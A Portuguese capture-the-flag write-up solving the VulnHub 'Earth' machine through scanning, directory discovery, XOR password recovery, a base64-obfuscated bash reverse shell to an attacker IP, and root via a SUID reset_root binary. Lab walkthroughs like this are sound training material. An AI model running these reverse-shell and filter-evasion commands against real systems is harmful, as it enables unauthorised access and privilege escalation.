# WriteUp_Earth
olá, aqui é o Caio aka Choujin, e hoje falarei sobre o teste realizado na máquina "Earth" da série "The Planets" do VulnHub, essa máquina está catalogada como um lado mais complicado do fácil, algo beirando o médio, e realmente, é perceptível o desafio a mais aqui se comparado com a última. Bom, vamos que vamos!!!!

### Passo 1: Varredura

essa etapa costuma ser extremamente padronizada então não vou me aprofundar muito nela, máquinas como as da série The Planets não entregam o IP então rodei **sudo arp-scan -l** e obtive o seguinte resultado:

<img width="783" height="207" alt="image" src="https://github.com/user-attachments/assets/8a36c3e4-96ad-42f7-bccc-9e411e78dc58" />

o de fim 104 é a vítimma! 

### Passo 2: Enumeração 

após achar o IP da vítima, utilizei **nmap -sC -sV -p- [ip alvo]** pra checar quais serviços estavam ativos e abertos na máquina

-sC: roda scripts NSE padrão

-sV: checa as versões dos serviços disponíveis

-p-: checa todas as portas

<img width="1207" height="427" alt="image" src="https://github.com/user-attachments/assets/e5e38e11-f10a-4237-84e8-e5224eda294b" />

achamos uma porta SSH e duas portas HTTP, uma sendo na porta 80 e uma na porta 443 contendo SSL, junto à isso achamos dois hostnames: earth.local e terratest.earth.local, adicionamos eles à lista de hosts com **sudo nano /etc/hosts**

### Passo 3: Exploit >:^)))

abrimos o navegador e ao acessar o earth.local nos deparamos com a seguinte tela:

<img width="1440" height="773" alt="image" src="https://github.com/user-attachments/assets/92ff1b28-61b5-4477-bda5-053dd1a6c35c" />

como eu não acho que o desafio aqui é mandar a mensagem correta pra Terra, procurei por diretórios escondidos com **gobuster dir -u http://url.alvo -w /caminho/pra/wordlist**

<img width="683" height="357" alt="image" src="https://github.com/user-attachments/assets/3e34900a-956f-4611-9ec9-bd64f0f2b3ca" />

/admin, é? legal :^) 

ao acessar a página:

<img width="1192" height="182" alt="image" src="https://github.com/user-attachments/assets/0c42b492-e05a-41a4-a7fc-16ea42b4182a" />

admin command tool e uma página de login... olha, parece importante :^)

mas por enquanto nada que eu possa fazer por aqui

prossigo então pra próxima página, terratest.earth.local e mme deparo com:

<img width="311" height="87" alt="image" src="https://github.com/user-attachments/assets/3b15fbf1-f9e2-4be7-b3f9-cccb5551bacd" />

nada. Absolutamente nada, de novo.

rodo então **gobuster dir -u https:/url.alvo -k -w /cainho/para/wordlist**, a adição da flag -k pula verificações de SSL, o que nos permite que a ferramenta encontre os diretórios 

<img width="793" height="437" alt="image" src="https://github.com/user-attachments/assets/7b24d5fd-8004-4b22-8922-fa6cdfcd22da" />

encontramos um robots.txt que nos pode ser útil, e dentro dele:

<img width="382" height="463" alt="image" src="https://github.com/user-attachments/assets/54d4b4af-e527-4ea8-9852-1cd1e9ac789f" />

outra página útil, testingnotes.txt

<img width="795" height="177" alt="image" src="https://github.com/user-attachments/assets/41bbdfd9-f24c-41f6-b988-52a0a4cc293c" />

aqui achamos informações genuinamente úteis:
- terra é o username

- o tipo de criptografia utilizado é XOR

- a chave da criptografia utilizada pode ser encontrada em testdata.txt

aqui utilizaremos de uma das chaves obtidas na earth.local e usaremos a descriptografia da ferramenta web **cyberchef**

<img width="1537" height="612" alt="image" src="https://github.com/user-attachments/assets/44df9564-b91f-4e95-852e-421c8e46974e" />

não sei vocês, mas isso aqui me pareeeece com uma senha... 

testando o usuário e a senha adquiridas:

<img width="1272" height="308" alt="image" src="https://github.com/user-attachments/assets/7768895a-3e01-4ead-a9d2-0296a58844e9" />

estamos dentro!!!! :^)

o que podemos fazer agora é tentar uma conexão remota com o alvo, pra esse caso, abrirei uma listening port com **nc -nlvp 5555**


<img width="296" height="85" alt="image" src="https://github.com/user-attachments/assets/e3eb8d4b-46d1-4caa-818e-a129165beeec" />

tentei me conectar utlizando de um reverse shell com o comando **bash -i >& /dev/tcp/10.0.0.1/5555 0>&1**, mas sem sucesso, o que aconteceu foi que eu fui deslogado. O que podemos tentar agora é camuflar o comando com base64 só pra garantir que os caractéres não estão sendo bloqueados, fazemos isso primeiro com **echo "[comando a ser executado]" | base64"** e depois com **echo [payload em base64] | bas64 -d | bash**, a flag -d decodifica o payload e o comando bash roda o comando automaticamente após decodificado, vejamos o que isso nos gera:

<img width="662" height="122" alt="image" src="https://github.com/user-attachments/assets/52ea9915-ed31-4b9a-8f59-bb7978b98a6b" />

gera que estammos dentro!! >:^))

após algumas buscas, encontramos a primeira flag de usuário em /var/earth_web

<img width="415" height="213" alt="image" src="https://github.com/user-attachments/assets/5b90ccc6-c540-4160-9ac6-9006ff0c78d6" />

genuinamente animador :^}

agora, procuraremos por arquivos com permissão SUID com o comando **find / -perm -4000 -type f 2>/dev/null** 

-/: procura a partir da raiz do sistema

-perm -4000: procura arquivos com a permissão SUID, isso é, executáveis que rodam com privilégio root

-type f: dita que só queremos arquivos, ou seja, sem diretórios e etc

-2>/dev/null: joga erros "no vazio" para mais clareza na hora de rodar o comando

<img width="502" height="338" alt="image" src="https://github.com/user-attachments/assets/00b81af4-9485-4921-adfc-d5db1d7cad77" />

encontramos um arquivo no mínimo interessante,  "reset_root", o que será que acontece se a gente o rodar?

<img width="376" height="83" alt="image" src="https://github.com/user-attachments/assets/c4d8b852-40c2-436f-8760-9c7224523bb4" />

hmmm, gatilhos não estão presentes? interessante

existe uma ferramenta chamada **ltrace** que rastreia funções de bibliotecas em um arquivo, aqui podemos utilizar ele mas primeiro preciso baixar o arquivo pra minha própria máquina usando do netcat e rodando **cat /usr/bin/reset_root > /caminho/pra/máquina**, depois de baixado, transformo o arquivo num executável com **chmod +x** e enfim rodando o ltrace

<img width="815" height="172" alt="image" src="https://github.com/user-attachments/assets/70f72a51-810e-45db-8311-fc047612689d" />

parece que temos 3 arquivos faltando, então voltemos à maquina alvo e criemos esses arquivos pra ver o que acontece

<img width="308" height="151" alt="image" src="https://github.com/user-attachments/assets/4ba046e5-c6d7-489c-97d3-9fc553043488" />

e ao tentar rodar o programa de novo...

<img width="540" height="96" alt="image" src="https://github.com/user-attachments/assets/2206ee1c-b8e9-43f6-9969-5f36dd863168" />

a senha de root é resetada!!! >:^) damos então **su root** com a senha adquirida

<img width="1100" height="780" alt="image" src="https://github.com/user-attachments/assets/7d1748c9-a26e-40fb-b08f-4b1acffd4179" />

e VOILÀ!!!! flag root encontrada com sucesso!!!

devo dizer, mesmo que não muito substancial, o salto de dificuldade desta máquina pra última foi bem perceptível na minha experiência, foi uma máquina muito proveitosa de se lidar, me fez parar por um tempo e pesquisar por soluções quando me senti preso como por exemplo o ltrace ou então mascarar o reverse shell com base64 pra burlar possíveis bloqueios, se enxergar evoluindo enquanto pratica é simplesmente gratificante, enfim, agradeço todos que se despuseram a ler, e até a próxima, ciaaao :^))))






































